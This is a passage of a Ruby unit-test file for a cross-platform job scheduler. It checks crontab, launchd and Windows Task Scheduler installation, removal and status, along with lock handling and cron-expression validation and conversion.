      { ok: true, exit_code: 0, stdout: "Updated user crontab.\n", stderr: "",
        backend: :crontab, platform: :linux }
    end

    scheduler.stub(:read_user_crontab, read) do
      scheduler.stub(:write_user_crontab, write) do
        assert scheduler.install![:ok]
        assert scheduler.remove![:ok]
      end
    end

    assert_equal [[:read, true], [:write, true], [:read, true], [:write, true]], observed
    assert_path_exists lock_path
    assert_equal 0o600, File.stat(lock_path).mode & 0o777 unless AuditManager::Platform.windows?
    assert written.all? { |content| content.include?("# keep-me") }, "external crontab lines must survive"
    assert_includes written.first, AuditManager::Scheduler::CRON_BEGIN
    refute_includes written.last, AuditManager::Scheduler::CRON_BEGIN
  end

  def test_scheduler_linux_concurrent_installs_serialize_updates
    crontab = +"# keep-me\n"
    crontab_mutex = Mutex.new
    read = -> { crontab_mutex.synchronize { { ok: true, content: crontab.dup } } }
    write = lambda do |content|
      crontab_mutex.synchronize { crontab.replace(content) }
      { ok: true, exit_code: 0, stdout: "", stderr: "", backend: :crontab, platform: :linux }
    end

    scheduler_a = AuditManager::Scheduler.new(@config, os: :linux)
    scheduler_b = AuditManager::Scheduler.new(@config, os: :linux)
    item_a = { "id" => "job-a", "cron_expr" => "0 1 * * *" }
    item_b = { "id" => "job-b", "cron_expr" => "0 2 * * *" }
    a_reading = Queue.new
    b_at_lock = Queue.new
    gate = Queue.new
    a_read = lambda do
      result = read.call
      a_reading << :reading
      Timeout.timeout(5) { gate.pop }
      result
    end
    original_with_lock = AuditManager::AtomicFile.method(:with_lock)
    lock_calls = 0
    lock_calls_lock = Mutex.new
    observed_with_lock = lambda do |lock_path, &block|
      is_second = lock_calls_lock.synchronize do
        lock_calls += 1
        lock_calls == 2
      end
      b_at_lock << :waiting if is_second && lock_path.end_with?(".klim-linux-crontab.lock")
      original_with_lock.call(lock_path, &block)
    end

    AuditManager::AtomicFile.stub(:with_lock, observed_with_lock) do
      scheduler_a.stub(:scheduled_items, [[item_a, :job]]) do
        scheduler_a.stub(:read_user_crontab, a_read) do
          scheduler_a.stub(:write_user_crontab, write) do
            scheduler_b.stub(:scheduled_items, [[item_b, :job]]) do
              scheduler_b.stub(:read_user_crontab, read) do
                scheduler_b.stub(:write_user_crontab, write) do
                  thread_a = Thread.new { scheduler_a.install! }
                  Timeout.timeout(5) { a_reading.pop }
                  thread_b = Thread.new { scheduler_b.install! }
                  # Wait for the contender to reach lock acquisition before
                  # letting the first writer finish (no sleep-based ordering).
                  Timeout.timeout(5) { b_at_lock.pop }
                  gate << :go
                  [thread_a, thread_b].each { |thread| Timeout.timeout(10) { thread.join } }
                end
              end
            end
          end
        end
      end
    end

    assert_includes crontab, "# keep-me"
    assert_includes crontab, "job-b"
    refute_includes crontab, "job-a"
  end

  def test_windows_task_command_carries_data_dir_and_valid_id
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    args = scheduler.build_schtasks_create_args({ "id" => "win-job", "cron_expr" => "0 2 * * *" }, :job, write_launcher: true)
    tr = args[args.index("/TR") + 1]
    launcher = File.join(@config.data_dir, "launchers", "klim-job-win-job.cmd")
    assert_equal "\"#{launcher.tr("/", "\\")}\"", tr
    assert_operator tr.length, :<=, AuditManager::Scheduler::WINDOWS_TR_MAX_LENGTH
    assert_path_exists launcher
    content = File.read(launcher)
    assert_includes content, "set \"KLIM_DATA_DIR=#{@config.data_dir}\""
    assert_includes content, "set \"PATH="
    assert_includes content, "run win-job"
    assert_includes args, "\\Klim\\klim-job-win-job"
  end

  def test_windows_task_command_env_assignment_does_not_store_literal_quotes
    # cmd.exe `set VAR="value"` keeps the quotes in the value; the whole
    # assignment must be quoted instead, including for backslash paths.
    windows_dir = "C:\\Users\\Alice\\AppData\\Local\\klim"
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    @config.stub(:data_dir, windows_dir) do
      content = scheduler.send(:windows_launcher_content, "win-job", kind: :job)
      assert_includes content, "set \"KLIM_DATA_DIR=#{windows_dir}\""
      refute_includes content, "set KLIM_DATA_DIR=\""
      assert_includes content, "set \"PATH="
    end
  end

  def test_cron_natively_supported_windows_fields
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    refute scheduler.cron_natively_supported?("0 2 1 12 *", :windows)
    refute scheduler.cron_natively_supported?("*/15 * * * *", :windows)
    assert_includes scheduler.cron_limitation("*/15 * * * *", :windows), "*/N"
    assert scheduler.cron_natively_supported?("0 2 * * 1-5", :windows)
  end

  def test_install_macos_reports_unsupported_cron_warning
    create_sample_job("sample-local-audit")
    jobs = JSON.parse(File.read(@config.jobs_file))
    jobs.each { |j| j["cron_expr"] = "*/15 * * * *" }
    File.write(@config.jobs_file, JSON.generate(jobs))

    agents_dir = File.join(@tmp_dir, "launch-agents")
    status = Struct.new(:success?).new(true)
    capture = ->(*_args, **_kwargs) { ["", "", status] }
    Open3.stub(:capture3, capture) do
      scheduler = AuditManager::Scheduler.new(@config, os: :macos)
      scheduler.stub(:launch_agents_dir, agents_dir) do
        result = scheduler.install!
        assert_includes result[:stderr], "cron_expr"
        assert_includes result[:stderr], "*/15 * * * *"
        refute result[:ok]
      end
    end
  end

  def test_scheduler_macos_remove_unloads_and_deletes_managed_plists
    agents_dir = File.join(@tmp_dir, "launch-agents-remove")
    FileUtils.mkdir_p(agents_dir)
    stale_job = File.join(agents_dir, "io.klim.old-job.plist")
    stale_chain = File.join(agents_dir, "io.klim.chain.old-chain.plist")
    unrelated = File.join(agents_dir, "com.example.other.plist")
    [stale_job, stale_chain, unrelated].each { |path| File.write(path, "<plist/>") }

    calls = []
    ok_status = Struct.new(:success?).new(true)
    capture = lambda do |*args, **_kwargs|
      calls << args
      ["", "", ok_status]
    end
    scheduler = AuditManager::Scheduler.new(@config, os: :macos)
    Open3.stub(:capture3, capture) do
      scheduler.stub(:launch_agents_dir, agents_dir) do
        result = scheduler.remove!
        assert result[:ok], result.inspect
        assert_equal 0, result[:exit_code]
        assert_equal :launchd, result[:backend]
        assert_equal :macos, result[:platform]
        assert_includes result[:stdout], "Removed #{stale_job}"
        assert_includes result[:stdout], "Removed #{stale_chain}"
        assert_empty result[:stderr]
        assert_equal [stale_job, stale_chain].sort, calls.map(&:last).sort
        assert(calls.all? { |args| args[0, 2] == ["launchctl", "unload"] })
        refute_path_exists stale_job
        refute_path_exists stale_chain
        assert_path_exists unrelated
      end
    end

    Open3.stub(:capture3, capture) do
      scheduler.stub(:launch_agents_dir, agents_dir) do
        assert_equal "No Klim LaunchAgents found.\n", scheduler.send(:remove_macos!)[:stdout]
      end
    end
  end

  def test_scheduler_macos_remove_and_status_handle_failures_and_enoent
    agents_dir = File.join(@tmp_dir, "launch-agents-fail")
    FileUtils.mkdir_p(agents_dir)
    plist = File.join(agents_dir, "io.klim.old.plist")
    File.write(plist, "<plist/>")
    scheduler = AuditManager::Scheduler.new(@config, os: :macos)

    fail_status = Struct.new(:success?).new(false)
    Open3.stub(:capture3, ["", "launchctl failed", fail_status]) do
      scheduler.stub(:launch_agents_dir, agents_dir) do
        result = scheduler.send(:remove_macos!)
        assert result[:ok], "unload failure must not block stale plist cleanup"
        refute_path_exists plist
      end
    end

    File.write(plist, "<plist/>")
    Open3.stub(:capture3, ->(*_args, **_kwargs) { raise Errno::ENOENT, "launchctl" }) do
      scheduler.stub(:launch_agents_dir, agents_dir) do
        result = scheduler.send(:remove_macos!)
        refute result[:ok]
        assert_equal 1, result[:exit_code]
        assert_includes result[:stderr], "launchctl"
      end
    end

    ok_status = Struct.new(:success?).new(true)
    Open3.stub(:capture3, ["PID Status Label\n123 0 io.klim.job\n456 0 com.example.other\n", "", ok_status]) do
      result = scheduler.send(:status_macos)
      assert result[:ok]
      assert_equal :launchd, result[:backend]
      assert_equal :macos, result[:platform]
      assert_includes result[:content], "io.klim.job"
      refute_includes result[:content], "com.example.other"
    end

    Open3.stub(:capture3, ["", "launchctl list failed", fail_status]) do
      result = scheduler.send(:status_macos)
      refute result[:ok]
      assert_equal "", result[:content]
      assert_equal "launchctl list failed", result[:error]
    end

    Open3.stub(:capture3, ->(*_args, **_kwargs) { raise Errno::ENOENT, "launchctl" }) do
      result = scheduler.send(:status_macos)
      refute result[:ok]
      assert_includes result[:error], "launchctl"
    end
  end

  def test_scheduler_windows_remove_deletes_stale_tasks_and_reports_failures
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    ok_status = Struct.new(:success?).new(true)
    fail_status = Struct.new(:success?).new(false)
    calls = []
    capture = lambda do |*args, **_kwargs|
      calls << args
      if args.include?("/Query")
        ["\"\\Klim\\job-a\",\"Job A\"\n\"\\Klim\\job-b\",\"Job B\"\n\"\\Klim\\gone\",\"\"\n", "", ok_status]
      elsif args.include?("\\Klim\\gone")
        ["", "ERROR: The task does not exist: cannot find", fail_status]
      else
        ["SUCCESS: Task deleted", "", ok_status]
      end
    end

    Open3.stub(:capture3, capture) do
      result = scheduler.remove!
      assert result[:ok], result.inspect
      assert_equal 0, result[:exit_code]
      assert_equal :task_scheduler, result[:backend]
      assert_equal :windows, result[:platform]
      assert_includes result[:stdout], "SUCCESS: Task deleted"
      assert_empty result[:stderr], "cannot find must be treated as already-removed"
      assert_equal 4, calls.size
      assert_includes calls[1], "/Delete"
      assert_includes calls[1], "\\Klim\\job-a"
    end

    delete_error = lambda do |*args, **_kwargs|
      if args.include?("/Query")
        ["\"\\Klim\\job-a\",\"Job A\"\n", "", ok_status]
      else
        ["", "ERROR: Access is denied", fail_status]
      end
    end
    Open3.stub(:capture3, delete_error) do
      result = scheduler.send(:remove_windows!)
      refute result[:ok]
      assert_equal 1, result[:exit_code]
      assert_includes result[:stderr], "\\Klim\\job-a: ERROR: Access is denied"
    end

    Open3.stub(:capture3, ["", "ERROR: Invalid query", fail_status]) do
      result = scheduler.send(:remove_windows!)
      refute result[:ok]
      assert_equal "ERROR: Invalid query", result[:stderr]
    end
    Open3.stub(:capture3, ->(*_args, **_kwargs) { raise Errno::ENOENT, "schtasks" }) do
      result = scheduler.send(:remove_windows!)
      refute result[:ok]
      assert_includes result[:stderr], "schtasks"
    end
  end

  def test_scheduler_windows_status_success_failure_and_enoent
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    ok_status = Struct.new(:success?).new(true)
    fail_status = Struct.new(:success?).new(false)

    Open3.stub(:capture3, ["Folder: \\Klim\nTaskName: \\Klim\\job-a\n", "", ok_status]) do
      result = scheduler.status
      assert result[:ok]
      assert_equal :task_scheduler, result[:backend]
      assert_equal :windows, result[:platform]
      assert_includes result[:content], "\\Klim\\job-a"
    end

    Open3.stub(:capture3, ["", "ERROR: No such folder", fail_status]) do
      result = scheduler.send(:status_windows)
      refute result[:ok]
      assert_equal "", result[:content]
      assert_equal "ERROR: No such folder", result[:error]
    end

    Open3.stub(:capture3, ->(*_args, **_kwargs) { raise Errno::ENOENT, "schtasks" }) do
      result = scheduler.send(:status_windows)
      refute result[:ok]
      assert_includes result[:error], "schtasks"
    end
  end

  def test_unrepresentable_schedules_are_not_installed
    # A warning must skip installation entirely: a task/plist with the wrong
    # schedule is worse than no task at all.
    File.write(@config.jobs_file, JSON.generate([
                                                  { "id" => "unsupported", "name" => "Unsupported", "enabled" => true,
                                                    "cron_expr" => "0 9 * * 1,3", "source_type" => "prompt", "agent_type" => "agy" }
                                                ]))

    # Windows: weekday lists are dropped by the old DAILY conversion.
    status = Struct.new(:success?).new(true)
    commands = []
    capture = lambda do |*args, **_kwargs|
      commands << args
      ["", "", status]
    end
    agents_dir = File.join(@tmp_dir, "launch-agents-skipped")
    Open3.stub(:capture3, capture) do
      scheduler = AuditManager::Scheduler.new(@config, os: :windows)
      result = scheduler.install!
      refute result[:ok]
      assert_includes result[:stderr], "Skipped job 'unsupported'"
      refute commands.any? { |args| args.include?("/Create") }, "must not create a mis-scheduled task"
      # The /Query stub returns no tasks, so there is nothing stale to delete;
      # the important assertion is that /Create was never invoked.
    end

    # macOS: Day+Weekday lists are ANDed by launchd, not ORed like cron.
    jobs = JSON.parse(File.read(@config.jobs_file))
    jobs.each { |j| j["cron_expr"] = "0 9 1 * 1" }
    File.write(@config.jobs_file, JSON.generate(jobs))
    Open3.stub(:capture3, ->(*_args, **_kwargs) { ["", "", status] }) do
      scheduler = AuditManager::Scheduler.new(@config, os: :macos)
      scheduler.stub(:launch_agents_dir, agents_dir) do
        result = scheduler.install!
        refute result[:ok]
        assert_includes result[:stderr], "Skipped job 'unsupported'"
        refute_includes result[:stdout], "Installed"
        refute_predicate Dir.glob(File.join(agents_dir, "io.klim.*.plist")), :any?
        assert_includes scheduler.preview[:stderr], "Skipped job 'unsupported'"
        refute_includes scheduler.preview[:stdout], "io.klim.unsupported.plist"
      end
    end
  end

  def test_every_minute_launchd_calendar_installs_without_warning
    scheduler = AuditManager::Scheduler.new(@config, os: :macos)
    item = { "id" => "minute", "cron_expr" => "* * * * *" }
    calendar = scheduler.send(:cron_to_launchd_calendar, scheduler.parse_cron(item["cron_expr"]))
    assert_empty calendar
    assert_nil scheduler.cron_warning(item, :job, :macos)
    plist = scheduler.build_launchd_plist(item, :job)
    assert_includes plist, "<key>StartCalendarInterval</key>"
    assert_match(%r{<key>StartCalendarInterval</key>\s*<dict>\s*</dict>}, plist)
    refute_includes plist, "<key>Minute</key>"

    # The schedule is exactly representable, so preview must include the
    # plist path rather than skipping the item entirely.
    File.write(@config.jobs_file, JSON.generate([
                                                  { "id" => "minute", "name" => "Minute", "enabled" => true,
                                                    "cron_expr" => "* * * * *", "source_type" => "prompt", "agent_type" => "agy" }
                                                ]))
    preview = scheduler.preview
    assert_includes preview[:stdout], "io.klim.minute.plist"
    assert_empty preview[:stderr]
  end

  def test_install_linux_marks_invalid_id_warning_as_failure
    create_sample_job("sample-local-audit")
    jobs = JSON.parse(File.read(@config.jobs_file))
    jobs << { "id" => "bad\nid", "name" => "Evil", "enabled" => true,
              "cron_expr" => "0 2 * * *", "source_type" => "prompt", "agent_type" => "agy" }
    File.write(@config.jobs_file, JSON.generate(jobs))

    write_result = { ok: true, exit_code: 0, stdout: "Updated user crontab.\n", stderr: "",
                     backend: :crontab, platform: :linux }
    scheduler = AuditManager::Scheduler.new(@config, os: :linux)
    scheduler.stub(:read_user_crontab, { ok: true, content: "" }) do
      scheduler.stub(:write_user_crontab, ->(_content) { write_result }) do
        result = scheduler.install!
        refute result[:ok]
        assert_equal 1, result[:exit_code]
        assert_includes result[:stderr], "invalid id"
      end
    end
  end

  def test_preview_and_install_windows_report_invalid_id_warnings
    create_sample_job("sample-local-audit")
    jobs = JSON.parse(File.read(@config.jobs_file))
    jobs << { "id" => "bad\nid", "name" => "Evil", "enabled" => true,
              "cron_expr" => "0 2 * * *", "source_type" => "prompt", "agent_type" => "agy" }
    File.write(@config.jobs_file, JSON.generate(jobs))

    preview = AuditManager::Scheduler.new(@config, os: :windows).preview
    refute preview[:ok]
    assert_includes preview[:stderr], "invalid id"

    status = Struct.new(:success?).new(true)
    capture = ->(*_args, **_kwargs) { ["", "", status] }
    Open3.stub(:capture3, capture) do
      result = AuditManager::Scheduler.new(@config, os: :windows).install!
      assert_includes result[:stderr], "invalid id"
    end
  end

  # Cron conversion semantics: each expression is checked on all three
  # backends for native-support reporting, warnings, and the generated
  # schedule. Conversions that change meaning must emit a clear warning.
  def cron_conversion_result(platform, expr)
    scheduler = AuditManager::Scheduler.new(@config, os: platform)
    item = { "id" => "cron-case", "cron_expr" => expr }
    schedule =
      begin
        case platform
        when :macos
          scheduler.send(:cron_to_launchd_calendar, scheduler.parse_cron(expr))
        when :windows
          scheduler.send(:cron_to_schtasks_schedule, scheduler.parse_cron(expr))
        else
          scheduler.send(:validated_cron_expr, expr)
        end
      rescue AuditManager::ValidationError
        :validation_error
      end
    warning =
      if platform == :linux
        scheduler.send(:cron_warnings).last
      else
        scheduler.cron_warning(item, :job, platform)
      end
    {
      supported: platform == :linux ? nil : scheduler.cron_natively_supported?(expr, platform),
      warning: warning,
      schedule: schedule
    }
  end

  def test_scheduler_cron_conversion_semantics_macos
    cases = [
      # expr, native?, warning fragment, calendar
      ["* * * * *", true, nil, {}],
      ["0 2 1 * 1", false, "AND", { "Minute" => 0, "Hour" => 2, "Day" => 1, "Weekday" => 1 }],
      ["JUNK * * * *", false, "invalid", :validation_error],
      ["0 2 L * #", false, "invalid", :validation_error],
      ["0 2 ? * *", false, "invalid", :validation_error],
      ["0 2 * * 6-1", false, "descending", :validation_error],
      ["0 2 * * 6-5", false, "descending", :validation_error],
      ["", false, "five fields", :validation_error],
      ["0 2 *", false, "five fields", :validation_error],
      ["0 2 * * * *", false, "five fields", :validation_error],
      ["garbage", false, "five fields", :validation_error],
      ["0 2 * * *", true, nil, { "Minute" => 0, "Hour" => 2 }],
      ["*/15 * * * *", false, "steps", {}],
      ["0 2 * * 7", true, nil, { "Minute" => 0, "Hour" => 2, "Weekday" => 0 }],
      ["0 2 * * 0", true, nil, { "Minute" => 0, "Hour" => 2, "Weekday" => 0 }],
      ["0 2 * * 6", true, nil, { "Minute" => 0, "Hour" => 2, "Weekday" => 6 }]
    ]

    cases.each do |expr, supported, warning_fragment, calendar|
      result = cron_conversion_result(:macos, expr)
      assert_equal supported, result[:supported], "native support for #{expr.inspect}"
      if warning_fragment
        refute_nil result[:warning], "expected a warning for #{expr.inspect}"
        assert_includes result[:warning], warning_fragment
      else
        assert_nil result[:warning], "unexpected warning for #{expr.inspect}: #{result[:warning]}"
      end
      assert_equal calendar, result[:schedule], "calendar for #{expr.inspect}"
    end
  end

  def test_scheduler_launchd_calendar_weekday_never_exceeds_six
    scheduler = AuditManager::Scheduler.new(@config, os: :macos)
    (0..7).each do |day|
      cal = scheduler.send(:cron_to_launchd_calendar, scheduler.parse_cron("0 2 * * #{day}"))
      assert_equal(day == 7 ? 0 : day, cal.fetch("Weekday"), "weekday #{day}")
      assert_operator cal.fetch("Weekday"), :<=, 6, "weekday #{day}"
    end
  end

  def test_scheduler_macos_preview_never_emits_weekday_seven
    create_sample_job("sample-local-audit")
    jobs = JSON.parse(File.read(@config.jobs_file))
    jobs.each { |j| j["cron_expr"] = "0 2 * * 7" }
    File.write(@config.jobs_file, JSON.generate(jobs))

    preview = AuditManager::Scheduler.new(@config, os: :macos).preview
    assert preview[:ok], preview[:stderr]
    assert_includes preview[:stdout], "<key>Weekday</key>\n      <integer>0</integer>"
    refute_includes preview[:stdout], "<key>Weekday</key>\n      <integer>7</integer>"
  end

  def test_scheduler_cron_conversion_semantics_windows
    cases = [
      # expr, native?, warning fragment, schtasks schedule
      ["* * * * *", false, "schtasks", ["/SC", "DAILY", "/ST", "02:00"]],
      ["0 2 1 * 1", false, "schtasks", ["/SC", "WEEKLY", "/D", "MON", "/ST", "02:00"]],
      ["JUNK * * * *", false, "invalid", :validation_error],
      ["0 2 L * #", false, "invalid", :validation_error],
      ["0 2 ? * *", false, "invalid", :validation_error],
      ["0 2 * * 6-1", false, "descending", :validation_error],
      ["0 2 * * 6-5", false, "descending", :validation_error],
      ["", false, "five fields", :validation_error],
      ["0 2 *", false, "five fields", :validation_error],
      ["0 2 * * * *", false, "five fields", :validation_error],
      ["garbage", false, "five fields", :validation_error],
      ["0 2 * * *", true, nil, ["/SC", "DAILY", "/ST", "02:00"]],
      ["*/15 * * * *", false, "cannot represent '*/N' steps", ["/SC", "MINUTE", "/MO", "15"]],
      ["0 9 * * 1-5", true, nil, ["/SC", "WEEKLY", "/D", "MON,TUE,WED,THU,FRI", "/ST", "09:00"]],
      # A wildcard hour in a daily/weekly schedule is replaced with 02:00,
      # collapsing an hourly job into one run per day/week.
      ["0 * * * *", false, "silently drop hour when converted to the daily schedule", ["/SC", "DAILY", "/ST", "02:00"]],
      ["30 * * * 1", false, "silently drop hour when converted to the weekly schedule", ["/SC", "WEEKLY", "/D", "MON", "/ST", "02:30"]],
      ["0 * * * 1-5", false, "silently drop hour when converted to the weekly schedule", ["/SC", "WEEKLY", "/D", "MON,TUE,WED,THU,FRI", "/ST", "02:00"]]
    ]

    cases.each do |expr, supported, warning_fragment, schedule|
      result = cron_conversion_result(:windows, expr)
      assert_equal supported, result[:supported], "native support for #{expr.inspect}"
      if warning_fragment
        refute_nil result[:warning], "expected a warning for #{expr.inspect}"
        assert_includes result[:warning], warning_fragment
      else
        assert_nil result[:warning], "unexpected warning for #{expr.inspect}: #{result[:warning]}"
      end
      assert_equal schedule, result[:schedule], "schedule for #{expr.inspect}"
      refute_includes result[:schedule].to_a, "", "empty /D for #{expr.inspect}" if result[:schedule].is_a?(Array)
    end
  end

  def test_windows_step_conversions_warn_when_dropping_constrained_fields
    # Each of these conversions silently discards a constrained field: the
    # generated schtasks schedule runs more often than the cron expression.
    {
      "*/15 * * * 1" => ["weekday", ["/SC", "MINUTE", "/MO", "15"]],
      "0 */2 * * *" => ["minute", ["/SC", "HOURLY", "/MO", "2"]],
      "*/15 */2 * * *" => ["hour", ["/SC", "MINUTE", "/MO", "15"]]
    }.each do |expr, (field, schedule)|
      result = cron_conversion_result(:windows, expr)
      refute result[:supported], "expected #{expr.inspect} to be reported as unsupported"
      refute_nil result[:warning], "expected a warning for #{expr.inspect}"
      assert_includes result[:warning], "silently drop #{field}"
      assert_equal schedule, result[:schedule], "schedule for #{expr.inspect}"
    end

    # Genuinely equivalent expressions must stay warning-free.
    ["0 9 * * 1-5", "0 2 * * *"].each do |expr|
      result = cron_conversion_result(:windows, expr)
      assert result[:supported], "expected #{expr.inspect} to remain natively supported"
      assert_nil result[:warning], "unexpected warning for #{expr.inspect}: #{result[:warning]}"
    end
  end

  def test_cron_validation_rejects_descending_ranges_inside_comma_lists
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    ["9-1,2", "1,9-1", "5-1,7-2", "6-1", "9-1", "5-1/2", "10-3/2"].each do |field|
      ["#{field} * * * *", "0 2 * * #{field}"].each do |expr|
        err = assert_raises(AuditManager::ValidationError, "expected #{expr.inspect} to be rejected") do
          scheduler.parse_cron(expr)
        end
        assert_includes err.message, "descending"
      end
    end

    ["1-5,7", "1,3,5"].each do |field|
      assert scheduler.valid_cron_expr?("#{field} * * * *"), "expected #{field} to be a valid minute field"
      assert scheduler.valid_cron_expr?("0 2 * * #{field}"), "expected #{field} to be a valid weekday field"
    end
  end

  def test_cron_validation_rejects_empty_segments_and_malformed_grammar
    scheduler = AuditManager::Scheduler.new(@config, os: :linux)

    # Malformed shapes used to either raise NoMethodError (empty comma
    # segments) or pass validation and produce crontab lines cron rejects.
    %w[1,,2 ,1 1- -1 *-5 1--2 **/2 1//2 1/2/3].each do |field|
      ["#{field} * * * *", "0 2 * * #{field}"].each do |expr|
        refute scheduler.valid_cron_expr?(expr), "expected #{expr.inspect} to be rejected"
      end
    end
    # Trailing commas leave an empty segment that Vixie/Debian cron rejects
    # with 'bad minute'/'bad day-of-week'; split(",", -1) must preserve it.
    ["1, * * * *", "1,, * * * *", "0 2 * * 1,", "0 2 * * 1,,"].each do |expr|
      err = assert_raises(AuditManager::ValidationError, "expected #{expr.inspect} to be rejected") do
        scheduler.parse_cron(expr)
      end
      assert_includes err.message, "invalid segment"
      refute scheduler.valid_cron_expr?(expr)
    end

    ["1,,2 * * * *", ",1 * * * *"].each do |expr|
      err = assert_raises(AuditManager::ValidationError) { scheduler.parse_cron(expr) }
      assert_includes err.message, "invalid segment"
    end

    # The malformed stored value must not crash any backend's preview.
    File.write(@config.jobs_file, JSON.generate([
                                                  { "id" => "broken", "name" => "Broken", "enabled" => true,
                                                    "cron_expr" => "1,,2 * * * *", "source_type" => "prompt", "agent_type" => "agy" }
                                                ]))
    %i[linux macos windows].each do |platform|
      result = AuditManager::Scheduler.new(@config, os: platform).preview
      assert_includes result[:stderr], "cron_expr", "expected a validation report on #{platform}"
    end
  end

  def test_cron_validation_rejects_out_of_bounds_numbers_and_zero_steps
    scheduler = AuditManager::Scheduler.new(@config, os: :linux)

    {
      "99 25 * * *" => ["1", "99", "0-59"],
      "0 2 32 13 *" => ["3", "32", "1-31"],
      "*/0 * * * *" => ["1", "0", "1-59"],
      "1-5/0 * * * *" => ["1", "0", "1-59"],
      "2-10/0 * * * *" => ["1", "0", "1-59"],
      "1,60 * * * *" => ["1", "60", "0-59"],
      "0 8-24 * * *" => ["2", "24", "0-23"],
      "*/61 * * * *" => ["1", "61", "1-59"],
      "* * * 13-14 *" => ["4", "13", "1-12"],
      "* * * * 8" => ["5", "8", "0-7"]
    }.each do |expr, (field_index, value, range)|
      err = assert_raises(AuditManager::ValidationError, "expected #{expr.inspect} to be rejected") do
        scheduler.parse_cron(expr)
      end
      assert_includes err.message, "field #{field_index}"
      assert_includes err.message, value
      assert_includes err.message, range
    end

    # Weekday 7 remains a valid Sunday alias and every documented fixture parses.
    ["*/15 * * * *", "0 9 * * 1-5", "*/30 * * * *", "0 2 1 * 1", "1-5,7 * * * *",
     "1,3,5 * * * *", "30 2 * * 1", "0 3 * * 1", "0 2 * * 7", "0 2 * * 0"].each do |expr|
      assert scheduler.valid_cron_expr?(expr), "expected #{expr.inspect} to be valid"
    end
  end

  def test_cron_validation_accepts_steps_inside_comma_lists
    scheduler = AuditManager::Scheduler.new(@config, os: :linux)

    ["*/2,3 * * * *", "*/15,0,30 * * * *", "9-17/3,20-23 * * * *"].each do |expr|
      assert scheduler.valid_cron_expr?(expr), "expected #{expr.inspect} to be valid"
    end

    {
      "*/0,3 * * * *" => ["1", "0", "1-59"],
      "*/99,3 * * * *" => ["1", "99", "1-59"]
    }.each do |expr, (field_index, value, range)|
      err = assert_raises(AuditManager::ValidationError, "expected #{expr.inspect} to be rejected") do
        scheduler.parse_cron(expr)
      end
      assert_includes err.message, "field #{field_index}"
      assert_includes err.message, value
      assert_includes err.message, range
    end
  end

  def test_cron_bounds_errors_are_actionable_in_previews
    ["99 25 * * *", "*/0 * * * *", "* * * * 8"].each do |expr|
      File.write(@config.jobs_file, JSON.generate([
                                                    { "id" => "cron-case", "name" => "Case", "enabled" => true,
                                                      "cron_expr" => expr, "source_type" => "prompt", "agent_type" => "agy" }
                                                  ]))
      %i[macos windows linux].each do |platform|
        result = AuditManager::Scheduler.new(@config, os: platform).preview
        assert_includes result[:stderr], "cron_expr", "expected cron error for #{expr.inspect} on #{platform}"
        assert_includes result[:stderr], "outside allowed range", "expected bounds detail for #{expr.inspect} on #{platform}"
      end
    end
  end

  def test_scheduler_cron_conversion_semantics_linux
    default = AuditManager::Config::DEFAULT_CRON_EXPR
    cases = [
      # expr, rendered expression, warning fragment
      ["* * * * *", "* * * * *", nil],
      ["0 2 1 * 1", "0 2 1 * 1", nil],
      ["JUNK * * * *", default, "invalid"],
      ["0 2 L * #", default, "invalid"],
      ["0 2 ? * *", default, "invalid"],
      ["0 2 * * 6-1", default, "descending"],
      ["0 2 * * 6-5", default, "descending"],
      ["", default, "five fields"],
      ["0 2 *", default, "five fields"],
      ["0 2 * * * *", default, "five fields"],
      ["garbage", default, "five fields"],
      ["0 2 * * *", "0 2 * * *", nil],
      ["*/15 * * * *", "*/15 * * * *", nil],
      ["0 9 * * 1-5", "0 9 * * 1-5", nil]
    ]

    cases.each do |expr, expected, warning_fragment|
      result = cron_conversion_result(:linux, expr)
      assert_equal expected, result[:schedule], "expression for #{expr.inspect}"
      if warning_fragment
        refute_nil result[:warning], "expected a warning for #{expr.inspect}"
        assert_includes result[:warning], warning_fragment
      else
        assert_nil result[:warning], "unexpected warning for #{expr.inspect}: #{result[:warning]}"
      end
    end
  end

  def test_scheduler_invalid_cron_previews_do_not_crash_and_report_errors
    ["JUNK * * * *", "0 2 L * #", "0 2 ? * *", "0 2 * * 6-1", "0 2 * * 6-5",
     "", "0 2 *", "0 2 * * * *", "garbage"].each do |expr|
      File.write(@config.jobs_file, JSON.generate([
                                                    { "id" => "cron-case", "name" => "Case", "enabled" => true,
                                                      "cron_expr" => expr, "source_type" => "prompt", "agent_type" => "agy" }
                                                  ]))
      %i[macos windows linux].each do |platform|
        result = AuditManager::Scheduler.new(@config, os: platform).preview
        if platform == :linux
          # Linux falls back to a safe default and reports a non-blocking warning.
          assert result[:ok], "Linux preview should fall back safely for #{expr.inspect}"
        else
          refute result[:ok], "expected failure for #{expr.inspect} on #{platform}"
        end
        assert_includes result[:stderr], "cron_expr", "expected validation error for #{expr.inspect} on #{platform}"
        refute_includes result[:stdout], "/D \"\"" if platform == :windows
      end
    end
  end

  def test_windows_launcher_keeps_tr_short_and_carries_env_and_args
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    long_path = ["C:\\Windows\\System32", *Array.new(20) { |i| "C:\\Program Files\\Vendor #{i}\\bin" }].join(";")
    ENV.stub(:fetch, ->(key, default = nil) { key == "PATH" ? long_path : default }) do
      assert_operator long_path.length, :>, AuditManager::Scheduler::WINDOWS_TR_MAX_LENGTH
      args = scheduler.build_schtasks_create_args({ "id" => "long-path-job", "cron_expr" => "0 2 * * *" }, :job, write_launcher: true)
      tr = args[args.index("/TR") + 1]
      launcher = File.join(@config.data_dir, "launchers", "klim-job-long-path-job.cmd")
      assert_operator tr.length, :<=, AuditManager::Scheduler::WINDOWS_TR_MAX_LENGTH
      assert_equal "\"#{launcher.tr("/", "\\")}\"", tr
      assert_path_exists launcher
      content = File.read(launcher)
      assert_includes content, "set \"PATH=#{long_path}\""
      assert_includes content, "set \"KLIM_DATA_DIR=#{@config.data_dir}\""
      assert_includes content, "run long-path-job"
    end
  end

  def test_windows_launcher_for_chain_and_tr_length_fail_closed
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    args = scheduler.build_schtasks_create_args({ "id" => "nightly", "cron_expr" => "0 2 * * *" }, :chain, write_launcher: true)
    tr = args[args.index("/TR") + 1]
    launcher = File.join(@config.data_dir, "launchers", "klim-chain-nightly.cmd")
    assert_equal "\"#{launcher.tr("/", "\\")}\"", tr
